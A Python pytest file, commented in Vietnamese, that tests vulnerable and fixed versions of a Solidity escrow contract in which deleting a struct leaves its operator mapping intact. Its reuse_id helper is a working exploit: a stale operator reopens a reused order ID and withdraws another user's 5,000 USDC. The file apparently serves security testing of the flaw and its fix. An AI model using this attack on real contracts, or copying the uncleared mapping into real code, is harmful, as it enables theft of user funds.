"""
Cặp state/Escrow (.sol): `delete` struct không xoá mapping operators bên trong.
Bối cảnh: mã đơn do người dùng chọn (ví dụ mã hoá đơn 7).
Kịch bản: attacker mở đơn 7 (1 USDC), tự đặt mình làm operator, rút đóng đơn; alice sau đó mở đơn 7 với 5.000 USDC;
          attacker (vẫn là operator cũ) gọi withdrawTo(7, attacker).
  Vuln : attacker lấy 5.000 USDC của alice.
  Fixed: withdrawTo revert "not allowed" (operator cũ đã bị xoá khi đóng đơn).
"""
import boa
import pytest

from tests.conftest import E18, MAX_UINT, load_dev

GROUP, EXT = "state", ".sol"
ORDER_ID = 7


@pytest.fixture(params=["Vuln_Escrow", "Fixed_Escrow"])
def escrow(request, usdc):
    return load_dev(GROUP, request.param + EXT, usdc.address)


def fund(usdc, who, spender, amount):
    usdc.mint(who, amount)
    with boa.env.prank(who):
        usdc.approve(spender, MAX_UINT)


def test_normal_usage(escrow, usdc, alice, deployer):
    """alice mở đơn, uỷ quyền deployer; người lạ không rút được; deployer rút trả alice; mã đơn dùng lại được."""
    fund(usdc, alice, escrow.address, 2_000 * E18)
    stranger = boa.env.generate_address("stranger")
    with boa.env.prank(alice):
        escrow.open(1, 1_000 * E18)
        with boa.reverts("id taken"):
            escrow.open(1, 1)
        escrow.setOperator(1, deployer)
    with boa.env.prank(stranger), boa.reverts("not allowed"):
        escrow.withdrawTo(1, stranger)
    escrow.withdrawTo(1, alice)
    assert usdc.balanceOf(alice) == 2_000 * E18 and escrow.orderOf(1) == ("0x" + "00" * 20, 0)
    with boa.env.prank(alice):
        escrow.open(1, 500 * E18)
        escrow.withdrawTo(1, alice)
    assert usdc.balanceOf(alice) == 2_000 * E18


def reuse_id(escrow, usdc, alice, attacker):
    fund(usdc, attacker, escrow.address, E18)
    fund(usdc, alice, escrow.address, 5_000 * E18)
    with boa.env.prank(attacker):
        escrow.open(ORDER_ID, E18)
        escrow.setOperator(ORDER_ID, attacker)
        escrow.withdrawTo(ORDER_ID, attacker)
    with boa.env.prank(alice):
        escrow.open(ORDER_ID, 5_000 * E18)
    with boa.env.prank(attacker):
        escrow.withdrawTo(ORDER_ID, attacker)
    return usdc.balanceOf(attacker) - E18


def test_exploit_vuln(usdc, alice, attacker):
    escrow = load_dev(GROUP, "Vuln_Escrow" + EXT, usdc.address)
    assert reuse_id(escrow, usdc, alice, attacker) == 5_000 * E18


def test_exploit_fixed(usdc, alice, attacker):
    escrow = load_dev(GROUP, "Fixed_Escrow" + EXT, usdc.address)
    with boa.reverts("not allowed"):
        reuse_id(escrow, usdc, alice, attacker)
